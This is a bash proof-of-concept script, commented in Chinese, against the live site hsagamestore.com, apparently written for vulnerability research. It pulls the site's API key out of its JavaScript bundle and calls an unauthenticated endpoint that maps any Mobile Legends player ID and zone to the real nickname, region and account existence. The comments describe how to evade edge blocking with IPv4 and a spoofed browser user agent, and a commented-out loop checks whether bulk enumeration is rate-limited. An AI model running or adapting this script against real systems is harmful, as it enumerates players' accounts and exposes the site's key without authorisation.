#!/usr/bin/env bash
# hsagamestore.com  GET /api/mlbb/double-check
#   任意 MLBB (player_id, zone_id) -> 真实游戏昵称 name / region 区服 / 首充2x四档 available
#   + 账号存在性预言机（HTTP 恒 200，靠 found / name / message 三态区分）
#
# 用法：
#   BASE=https://hsagamestore.com bash poc.sh <player_id> <zone_id> [<期望昵称，取 coupon-feed 的 ign>]
#
# 前置（缺一即假阴性）：
#   1) 出口必须是 IPv4 —— IPv6 出口会被边缘 IP 级封禁
#   2) 必须带浏览器 UA —— 否则 nginx 回 403 / 162B HTML，看起来像"被拦"
#   3) curl --noproxy '*' 直连（或改用平台记录代理，二者择一，别混）
#   4) X-API-Key 每次从线上 bundle 现取，不抄死值（随构建轮换）

set -u
BASE="${BASE:-https://hsagamestore.com}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
PID="${1:?need player_id}"
ZONE="${2:?need zone_id}"
IGN="${3:-}"

CURL=(curl -sS --noproxy '*' -4 -m 20 -A "$UA")

# ---------- 0) 现取 64 位 X-API-Key ----------
JS=$("${CURL[@]}" "$BASE/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
echo "[*] bundle = $JS"
[ -n "$JS" ] || { echo "[-] 首页没引到主包：抓首页全部 .js 后全文搜 'X-API-Key'"; exit 2; }
"${CURL[@]}" "$BASE$JS" -o app.js
K=$(grep -ohE '[0-9a-f]{64}' app.js | sort -u | head -1)
echo "[*] key = ${K:0:6}...(len=${#K})"
[ "${#K}" -eq 64 ] || { echo "[-] key 提取失败：主包改名/混淆，改用 grep -oh 'X-API-Key[^,;]*'"; exit 2; }

# ---------- 1) 四态基线：排除边缘层统一伪造 200 ----------
echo; echo "=== 基线（四态必须互异）==="
"${CURL[@]}" -H "X-API-Key: $K" "$BASE/api/store-status" -o /dev/null -w 'store-status 带key   -> %{http_code} / %{size_download}B (期望 200)\n'
"${CURL[@]}" -H "X-API-Key: $K" "$BASE/api/zz-nope-79745x" -o /dev/null -w '随机路径 带key       -> %{http_code} / %{size_download}B (期望 404/22B)\n'
"${CURL[@]}" "$BASE/api/mlbb/double-check?id=$PID&zone=$ZONE" -o /dev/null -w '同 URL 不带 key      -> %{http_code} / %{size_download}B (期望 403/50B)\n'
"${CURL[@]}" -H "X-API-Key: $K" "$BASE/api/mlbb/double-check?id=$PID" -o /dev/null -w '缺 zone              -> %{http_code} / %{size_download}B (期望 422)\n'

# ---------- 2) 主判据：真实 id+zone -> found:true + 真实昵称 ----------
echo; echo "=== 主判据 GET /api/mlbb/double-check?id=$PID&zone=$ZONE ==="
R=$("${CURL[@]}" -H "X-API-Key: $K" "$BASE/api/mlbb/double-check?id=$PID&zone=$ZONE")
echo "$R"
echo "$R" | grep -q '"found":true' \
  || echo "[!] found!=true：该 (player_id,zone) 不存在，或游戏侧查询失败 —— 换 coupon-feed 里的真实三件套重试，别当阴性结论"
if [ -n "$IGN" ]; then
  echo "$R" | grep -qF "\"name\":\"$IGN\"" \
    && echo "[+] name 与 coupon-feed 的 ign 逐字节一致 => 服务端确向 MLBB 侧查询，非伪造壳" \
    || echo "[-] name 与对照 ign 不一致：可能改名/易主，或该 route 已回退为占位实现"
fi

# ---------- 3) 阴性对照：不存在 id / 真实 id + 错 zone ----------
echo; echo "=== 阴性对照（证明是预言机而不是"什么都 true"）==="
echo -n '不存在 id 88888888/8888   -> '; "${CURL[@]}" -H "X-API-Key: $K" "$BASE/api/mlbb/double-check?id=88888888&zone=8888"; echo
echo -n "真实 id + 错 zone $PID/9999 -> "; "${CURL[@]}" -H "X-API-Key: $K" "$BASE/api/mlbb/double-check?id=$PID&zone=9999"; echo

# ---------- 4) 频控（可选；会连发 10 次，只发 GET，零写） ----------
# for i in $(seq 10); do
#   "${CURL[@]}" -H "X-API-Key: $K" "$BASE/api/mlbb/double-check?id=$PID&zone=$ZONE" -o /dev/null -w '%{http_code} '
# done; echo
#   期望：10 个 200、0 个 429 => 可批量枚举

# ---------- 判据汇总 ----------
# 命中（同时成立）：
#   a. 仅带 X-API-Key、无 Authorization/Cookie/账号 -> 200 且 found:true、name 非空
#   b. 至少 1 组 name 与 /api/coupon-feed 公布的 ign 逐字节一致（排除伪造壳）
#   c. 不存在 id -> 200 / found:false / name:"" / 固定 message；真实 id+错 zone 同形态
#   d. 无 key -> 403/50B；随机路径 -> 404/22B（排除边缘层伪 200）
# 危害边界：纯只读、零写；不返回邮箱/手机号/站内 uid/余额/订单/券码，不能登录或接管。
#           泄露的是 MLBB 游戏侧身份（昵称+区服+首充双倍档位）与账号存在性。